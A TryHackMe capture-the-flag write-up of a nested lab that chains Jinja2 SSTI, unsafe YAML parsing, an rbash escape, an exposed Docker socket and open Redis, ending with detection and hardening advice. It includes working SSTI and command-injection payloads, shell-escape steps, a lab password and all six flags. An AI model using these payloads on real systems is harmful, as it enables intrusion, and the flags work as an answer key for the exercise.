---
title: "SQ6: The Matryoshka SSTI, YAML and Container Security"
description: "Trace SSTI, unsafe YAML parsing, SUID restrictions and Docker socket access across nested containers in a Cypher Creek boot-to-root lab."
permalink: /side-quests/sq6-the-matryoshka/
tags:
  - "TryHackMe"
  - "Advent of Cyber 2026"
  - "Cypher Creek"
  - "SideQuest"
  - "Linux Security"
---

# SQ6: The Matryoshka SSTI, YAML and Container Security

## Learning focus

This nested investigation explains how an SSTI result, unsafe file ingestion, restricted-shell escape and Docker trust can expose separate boundaries. A shell in one stage is not treated as host compromise without later evidence.

<p align="center">
  <img src="https://img.shields.io/badge/TryHackMe-SideQuest%206-red?style=for-the-badge" alt="TryHackMe SQ6" />
  <img src="https://img.shields.io/badge/Difficulty-Hard-orange?style=for-the-badge" alt="Hard" />
  <img src="https://img.shields.io/badge/Category-Boot%202%20Root%20%2B%20Nesting-blue?style=for-the-badge" alt="Boot 2 Root" />
  <img src="https://img.shields.io/badge/Status-Completed-success?style=for-the-badge" alt="Completed" />
</p>

## 📌 Room Information

| Field | Details |
|---|---|
| Platform | TryHackMe |
| Event | Advent of Cyber 2026 |
| Room | SQ6 — The Matryoshka |
| Difficulty | Hard |
| Category | Boot 2 Root + Nesting |
| Points | 90 |
| Completion | 100% |
| Flags | 6/6 |

**Room:** https://tryhackme.com/room/sq6-the-matryoshka-h34s

---

## 🎯 Objective

The objective was to investigate a machine disguised as a civic telemetry node and uncover the infrastructure hidden behind it.

The challenge involved multiple layers of exploitation and privilege boundaries. Each successful step exposed another service or system that had to be investigated.

The main areas of investigation were:

- Web application exploitation.
- Server-Side Template Injection (SSTI).
- FTP-based file ingestion.
- Path traversal.
- Unsafe YAML deserialization.
- Linux restricted-shell escape.
- SUID binary investigation.
- Internal network pivoting.
- Docker socket exposure.
- AppArmor and container isolation.
- Redis service investigation.

### Evidence boundary

The accepted findings below are tied to the lab instance: the target address, ports and exact output may differ in another attempt. A successful payload or shell in one container establishes the boundary reached at that stage; it does not imply that every later service was compromised automatically. Each flag was recovered by following a separate trust or configuration weakness.

Before moving between phases, I used the new identity and host context to decide whether the next action was a web check, file-system check, network pivot or privilege check. This prevents a payload result from being mistaken for a container-escape result until host or service evidence confirms the transition.

## 🧰 Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning and service enumeration |
| curl | HTTP requests and endpoint testing |
| FTP / Python ftplib | FTP enumeration and file uploads |
| Python 3 | Payload construction and automation |
| SSH | Remote access to the gate |
| Redis CLI | Redis key and value inspection |
| Linux utilities | Filesystem and permission investigation |
| Docker CLI | Container and Docker socket investigation |
| Bash | Shell interaction and command execution |

---

### 🔍 Phase 1 — Initial Reconnaissance

## 1.1 Prepare the target

Start the TryHackMe lab machine and wait until it is fully running.

Set the target IP shown under the **Lab Machine** information:

```bash
export TARGET="YOUR_LAB_MACHINE_IP"
```

Note: The AttackBox IP is the attacker machine address. It is not necessarily the target address.

## 1.2 Full TCP port scan

```bash
mkdir -p ~/sq6-matryoshka
cd ~/sq6-matryoshka

sudo nmap -Pn -n -p- --open -T4 \
  --min-rate 2000 \
  -oN full-port-scan.txt "$TARGET"
```

## 1.3 Service enumeration

```bash
PORTS=$(grep -oE '^[0-9]+/tcp' full-port-scan.txt |
  cut -d/ -f1 | paste -sd,)

echo "$PORTS"

sudo nmap -Pn -n -sC -sV -p "$PORTS" \
  -oN service-scan.txt "$TARGET"
```

The following ports were relevant in the walkthrough instance. Confirm them against your own scan because lab instances and network mappings can differ.

| Port | Service | Investigation |
|---:|---|---|
| 5723 | Operator Portal | Jinja2 SSTI |
| 7319 | Anonymous FTP | Telemetry file ingestion |
| 2341 | Redis | Independent side flag |
| 4117 | SSH | Restricted relay account |

**Important observation:** Many services advertised by the machine were decoys. The useful attack path came from understanding how the internal services exchanged data.

---

## 🧱 Phase 2 — Flag 1: Through the First Wall

**Vulnerability:** Server-Side Template Injection (SSTI)

The first entry point was the Operator Portal.

The `/status` endpoint accepted a `node` parameter. The application used Jinja2 template rendering, which meant that user input could be evaluated as a template expression.

## 2.1 Test for SSTI

{% raw %}
```bash
curl -G \
  --data-urlencode 'node={{7*7}}' \
  "http://$TARGET:5723/status"
```
{% endraw %}

A response containing `49` indicates that the expression was evaluated.

## 2.2 Read the portal flag

The template context could be used to reach Python functionality and execute a command inside the portal container.

{% raw %}
```bash
curl -G \
  --data-urlencode "node={{lipsum.__globals__['__builtins__']['__import__']('subprocess').check_output('cat /app/flag.txt',shell=True,text=True)}}" \
  "http://$TARGET:5723/status"
```
{% endraw %}

**Flag 1:**

```text
THM{the_portal_was_only_the_first_wall}
```

## 2.3 Investigate the portal configuration

The portal foothold also provided access to configuration files that described the internal telemetry pipeline.

One important file was:

```text
/etc/relay/pipeline.conf
```

The configuration identified the following components:

- Dropbox: anonymous FTP service.
- Collector: normalises uploaded telemetry.
- Builder: processes manifests from the normalised data directory.

This was the first major clue: the internal attack path was based on data moving between services.

---

## 🌊 Phase 3 — Flag 2: Feed the Stream and See What It Builds

**Vulnerabilities:** File-path manipulation and unsafe YAML deserialization.

This was the most important stage of the challenge because it connected the FTP ingestion service to the builder.

## 3.1 Investigate the FTP service

The external FTP service was available on port `7319` in the observed instance.

Connect:

```bash
ftp "$TARGET" 7319
```

Use anonymous login when prompted.

Alternatively, enumerate the FTP service with Python:

```python
from ftplib import FTP

ftp = FTP()
ftp.connect("YOUR_LAB_MACHINE_IP", 7319)
ftp.login()

print(ftp.nlst())

ftp.quit()
```

Inspect the sample telemetry file and processing receipts. The sample established the record structure:

```text
timestamp|source|message
```

For example:

```text
2024-03-11T09:14:02|creekside_inn|heartbeat ok; queue depth 3
2024-03-11T09:14:08|millpond_house|telemetry batch accepted
```

## 3.2 Understand the collector

The collector processed uploaded `.log` files and wrote normalised records into a shared volume.

The important behaviour was that the source field influenced the destination path used when writing a record.

The collector's receipt files were useful for checking:

- Whether a log file was processed.
- How many records were read.
- Whether the destination path was accepted.
- Where the record was written.

The investigation showed that path manipulation could be used to influence file placement.

## 3.3 Identify the builder's watched directory

The builder did not expose a useful listening TCP service.

The important information was discovered through the shared storage arrangement:

```text
/ingest/normalized/manifests
```

The builder watched this directory for incoming manifests.

The relevant extension in the observed instance was:

```text
.yml
```

Files using other extensions were not picked up by the watcher.

## 3.4 Identify unsafe YAML parsing

The builder used an unsafe YAML loader:

```python
yaml.load(raw, Loader=yaml.Loader)
```

This is dangerous because certain YAML object tags can instantiate Python objects and trigger behaviour during parsing.

The relevant concept was Python object construction through:

```yaml
!!python/object/apply:os.system
```

A manifest placed in the watched directory could therefore become a code-execution path in the builder container.

## 3.5 Understanding the execution path

The overall processing chain was:

```text
Anonymous FTP
      |
      v
Uploaded telemetry .log file
      |
      v
Collector processes records
      |
      v
Shared normalised volume
      |
      v
manifests/*.yml
      |
      v
Builder parses YAML
      |
      v
Unsafe YAML object construction
      |
      v
Command execution in builder container
```

The builder's environment also exposed relay deployment configuration for the next stage:

```text
RELAY_DEPLOY_HOST=gate
RELAY_DEPLOY_USER=relay
RELAY_DEPLOY_PASS=CypherStream2026!
```

The builder flag was stored at:

```text
/opt/build/flag.txt
```

For reliable investigation, verify that the collector receipt reports the expected destination and check whether the builder consumed the manifest. A processed `.yml` may be deleted after execution, so an empty inbox does not necessarily indicate a failed or crashed service.

**Flag 2:**

```text
THM{the_stream_compiles_what_you_feed_it}
```

---

## 🐚 Phase 4 — Flag 3: A Shell That Isn't a Shell

**Vulnerability:** Restricted-shell escape and SUID helper investigation.

The previous stage exposed the relay credentials needed to connect to the gate.

## 4.1 Connect through SSH

```bash
ssh relay@"$TARGET" -p 4117
```

Use the relay password recovered from the builder configuration.

The login opened a restricted Bash environment:

```text
rbash
```

The restricted shell limited the commands available through the user's PATH.

The allowed command set included:

```text
cat
echo
id
ls
pwd
vi
whoami
```

## 4.2 Investigate the available binaries

The editor `vi` was especially interesting because editors can provide shell integration.

The challenge's restriction was not sufficient to prevent every command-execution path through the editor.

Inside `vi`, the shell could be changed to a normal Bash interpreter:

```text
:set shell=/bin/bash
:set shellcmdflag=-c
```

A shell command could then be invoked from the editor.

## 4.3 Investigate the SUID helper

The gate contained a root-owned SUID helper:

```text
/usr/local/bin/relay-token
```

Inspect its permissions:

```bash
ls -la /usr/local/bin/relay-token
```

The helper was intended to expose the gate's local flag.

Run it from the permitted editor shell:

```bash
/usr/local/bin/relay-token
```

**Flag 3:**

```text
THM{a_shell_that_isnt_a_shell}
```

## 4.4 Investigate the second network

The gate was dual-homed.

It had access to the original challenge network and a second internal network:

```text
172.20.0.0/16
```

This was the next important pivot in the challenge.

A restricted shell inside one container was not the end of the investigation. The second network exposed the internal deployment infrastructure.

---

## 📦 Phase 5 — Flag 4: Out of the Box

**Vulnerability:** Unauthenticated deploy runner and host filesystem exposure.

The second internal network contained a service identified as the Cypher Relay deploy runner.

In the observed instance, it was available at:

```text
172.20.0.2:8000
```

The endpoint accepted deployment commands through an HTTP POST request.

## 5.1 Investigate the deploy runner

From the gate's shell:

```bash
curl -s http://172.20.0.2:8000/
```

The response described the deployment endpoint.

The relevant endpoint was:

```text
POST /deploy
```

The service accepted a shell command in the request body.

## 5.2 Identify the execution context

The deployment runner executed commands as root inside its sandbox.

It also exposed the host filesystem through:

```text
/host
```

Inspect the mount and the relevant directories:

```bash
curl -s http://172.20.0.2:8000/deploy \
  -d 'id; ls -la /host; ls -la /host/root'
```

The host root flag was located at:

```text
/host/root/host_root.flag
```

Read it through the deployment endpoint:

```bash
curl -s http://172.20.0.2:8000/deploy \
  -d 'cat /host/root/host_root.flag'
```

**Flag 4:**

```text
THM{the_socket_was_the_skeleton_key}
```

This stage demonstrated the danger of exposing an unauthenticated command-execution service with a host filesystem mount.

---

## 🧩 Phase 6 — Flag 5: Past the Last Wall

**Vulnerability:** Docker socket exposure and container security-context weakness.

The deployment sandbox was running with root privileges, but direct access to the protected vault was blocked.

The important clue was that the host Docker socket was available through the mounted host filesystem:

```text
/host/run/docker.sock
```

A Docker socket grants powerful control over the host's container runtime. Access to it can therefore undermine the isolation expected from an ordinary application container.

## 6.1 Understand the AppArmor restriction

The protected vault path was:

```text
/host/opt/relay/vault
```

Direct access was denied by the deployment sandbox's security confinement.

The key lesson was that being root inside a container does not automatically mean being unrestricted on the host.

## 6.2 Identify the Docker client and loader

The observed deployment environment used Alpine Linux, while the host's Docker client depended on glibc.

Running the host binary directly could return a misleading `not found` error because its dynamic loader was unavailable in the sandbox's normal execution environment.

The host loader was located at:

```text
/host/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
```

The host Docker client was located at:

```text
/host/usr/bin/docker
```

## 6.3 Use the host Docker socket

The host Docker client could be invoked through its own loader while pointing it at the mounted Docker socket.

The Docker socket endpoint was:

```text
unix:///host/run/docker.sock
```

A container launched through the host runtime could have the host root filesystem mounted inside it. That new container would not automatically inherit the same AppArmor path restriction as the original deployment sandbox.

The protected flag was stored at:

```text
/opt/relay/vault/flag.txt
```

The important security finding was that the exposed Docker socket defeated the isolation boundary that had blocked direct access to the vault.

**Flag 5:**

```text
THM{root_in_a_box_is_not_root_on_the_mountain}
```

---

## 🗝️ Phase 7 — Flag 6: The One Service Standing All Alone

**Vulnerability:** Unauthenticated Redis exposure.

The final flag was independent of the main nested exploitation chain.

During enumeration, Redis was discovered on external port `2341` in the observed instance.

The service did not require authentication.

## 7.1 Enumerate Redis keys

```bash
redis-cli -h "$TARGET" -p 2341 --raw KEYS '*'
```

One of the relevant keys was:

```text
cypher:side_flag
```

## 7.2 Retrieve the side flag

```bash
redis-cli -h "$TARGET" -p 2341 --raw GET cypher:side_flag
```

**Flag 6:**

```text
THM{nothing_in_this_town_is_where_it_should_be}
```

This final finding demonstrated that not every useful service needs to be part of the main privilege-escalation path.

---

## 🚩 All Six Accepted Flags

<details>
<summary>🔐 Click to reveal all six flags</summary>

| # | Objective | Accepted Flag |
|---:|---|---|
| 1 | Through the first wall | `THM{the_portal_was_only_the_first_wall}` |
| 2 | Feed the stream and see what it builds | `THM{the_stream_compiles_what_you_feed_it}` |
| 3 | A shell that isn't a shell | `THM{a_shell_that_isnt_a_shell}` |
| 4 | Out of the box | `THM{the_socket_was_the_skeleton_key}` |
| 5 | Past the last wall | `THM{root_in_a_box_is_not_root_on_the_mountain}` |
| 6 | The one service standing all alone | `THM{nothing_in_this_town_is_where_it_should_be}` |

</details>

---

## 🔗 Complete Attack Chain

```text
1. Reconnaissance
   |
   v
2. Operator Portal
   Jinja2 SSTI
   |
   v
3. Anonymous FTP
   Collector path manipulation
   |
   v
4. Builder
   Unsafe YAML deserialization
   |
   v
5. Gate
   Restricted rbash
   SUID helper
   |
   v
6. Internal network
   Deploy runner
   |
   v
7. Host filesystem mount
   Host root flag
   |
   v
8. Docker socket
   Container security boundary bypass
   Protected vault flag

Separate branch:
   |
   v
Redis
Unauthenticated side flag
```

---

## 🧠 Key Technical Concepts Learned

| Domain | Concepts |
|---|---|
| Web Security | Jinja2 SSTI, template injection, server-side execution |
| File Security | FTP ingestion, path traversal, arbitrary file placement |
| Deserialization | Unsafe YAML loading, Python object construction |
| Linux Security | Restricted Bash, SUID binaries, shell escape |
| Network Security | Service enumeration, internal subnet discovery, network pivoting |
| Container Security | Docker socket exposure, host mounts, container isolation |
| Linux Hardening | AppArmor, least privilege, filesystem permissions |
| Database Security | Redis exposure, unauthenticated key access |
| Privilege Escalation | Multiple trust-boundary failures across services |

---

## 🛡️ SOC Analyst L1 / Blue Team Relevance

This challenge was particularly useful for understanding how an intrusion can move across multiple connected services.

A SOC analyst should not investigate each alert in isolation. The challenge showed why process activity, file access, network connections, and infrastructure changes should be correlated.

## 1. Web Application Monitoring

Potential indicators:

- Unexpected template expressions in HTTP parameters.
- Web-server processes spawning shells or interpreters.
- Unusual child processes spawned by a Flask application.
- Suspicious requests to status or diagnostic endpoints.

## 2. File Ingestion Monitoring

Potential indicators:

- Unexpected FTP uploads.
- Path traversal strings in filenames or record fields.
- Unexpected file extensions in processing directories.
- Collector processes writing outside approved directories.
- Manifest files containing executable object tags.

## 3. Linux Endpoint Monitoring

Potential indicators:

- Unexpected SSH activity against service accounts.
- Restricted-shell users invoking editors.
- Unusual execution of SUID binaries.
- Unexpected shell processes launched by privileged utilities.

## 4. Network Monitoring

Potential indicators:

- Unexpected connections between container subnets.
- Connections from application containers to Redis.
- Deployment services receiving unusual POST requests.
- Unexpected access to internal infrastructure services.

## 5. Container Security Monitoring

Potential indicators:

- Unexpected access to `docker.sock`.
- New containers created by application or deployment accounts.
- Containers launched with host filesystem mounts.
- Unexpected changes to container capabilities or security profiles.

## 6. Redis Monitoring

Potential indicators:

- Connections without authentication.
- Unexpected `KEYS` and `GET` commands.
- Sensitive information stored in accessible Redis keys.
- Access from containers that should not communicate with Redis.

---

## 🔐 Defensive Recommendations

| Weakness | Recommended defence |
|---|---|
| SSTI | Never evaluate untrusted template input; use safe rendering patterns |
| FTP path manipulation | Canonicalise paths and enforce allow-listed destinations |
| Unsafe YAML deserialization | Use safe YAML parsing and strict schema validation |
| Restricted-shell escape | Apply real least-privilege controls; do not rely on restricted shells alone |
| SUID helper abuse | Review SUID binaries and minimise privileged functionality |
| Unauthenticated deploy runner | Require strong authentication and authorisation |
| Host filesystem exposure | Avoid unnecessary host mounts and restrict mount permissions |
| Docker socket exposure | Keep Docker socket inaccessible to untrusted workloads |
| AppArmor limitations | Enforce least privilege and use mandatory access controls as defence in depth |
| Redis exposure | Require authentication, restrict network access, and avoid storing secrets in exposed keys |

---

## 📚 What I Learned

The biggest takeaway from SQ6 was that a system can look like ordinary infrastructure while hiding multiple weaknesses across connected services.

The challenge required more than finding open ports. It required understanding:

1. How data moves between applications and containers.
2. How one weak file-processing component can compromise another service.
3. Why unsafe deserialization creates serious execution risks.
4. Why restricted shells and container boundaries should not be treated as perfect security controls.
5. How Docker socket access can undermine host isolation.
6. Why independent exposed services must still be investigated.

Most importantly, I learned to connect offensive findings with the defensive evidence a SOC analyst should monitor.

---

## 🎯 Connection to My SOC Analyst L1 Goal

SQ6 strengthened my understanding of the following SOC-relevant skills:

| SOC Skill | SQ6 Learning |
|---|---|
| Web attack investigation | SSTI and suspicious HTTP requests |
| Linux process investigation | Unexpected shell and interpreter execution |
| File integrity monitoring | Unusual writes and path traversal |
| Authentication monitoring | SSH access and service-account usage |
| Network detection | Internal container-to-container communication |
| Vulnerability investigation | Unsafe YAML deserialization |
| Privilege escalation detection | SUID execution and shell escape |
| Container monitoring | Docker socket access and container creation |
| Incident correlation | Connecting multiple stages of an intrusion |
| Technical reporting | Documenting findings and defensive recommendations |

**Career target:** SOC Analyst L1 / Blue Team.

---

## ✅ Completion Summary

| Metric | Result |
|---|---:|
| Room completion | 100% |
| Flags accepted | 6/6 |
| Difficulty | Hard |
| Points earned | 90 |
| SideQuest completed | SQ6 |
| Total completed SideQuests | 6/6 |
| Total SideQuest points | 390 |

**TryHackMe SQ6 — The Matryoshka: Successfully completed.**

---

## 🔗 References

- [TryHackMe — SQ6: The Matryoshka](https://tryhackme.com/room/sq6-the-matryoshka-h34s)
- [OWASP WSTG — Server-side Template Injection](https://wstg.owasp.org/latest/11-Injection/07-Server-side_Template_Injection/)
- [Jinja — Template Designer Documentation](https://jinja.palletsprojects.com/en/latest/templates/)
- [Docker — Use the Docker API or SDK](https://docs.docker.com/engine/api/)
- [Redis — Security](https://redis.io/docs/latest/operate/oss_and_stack/management/security/)
- [My Advent of Cyber 2026 GitHub Repository](https://github.com/arpitkumar28/Advent-of-Cyber-2026)
- [TryHackMe Profile](https://tryhackme.com/p/ArpitKumar28)
- [LinkedIn Profile](https://www.linkedin.com/in/arpitkumar0211/)

---

*These notes document an authorised TryHackMe learning environment. Use the described techniques only in systems where you have permission to test.*

---

## Related write-ups

[Cypher Creek SideQuest index](../../index.md) · [Previous SideQuest: SQ5](../sq5-silent-night/index.md) · [Day 24 final showdown](../../day-24/index.md) · [Next SideQuest: SQ7](../sq7-peak-404/index.md)
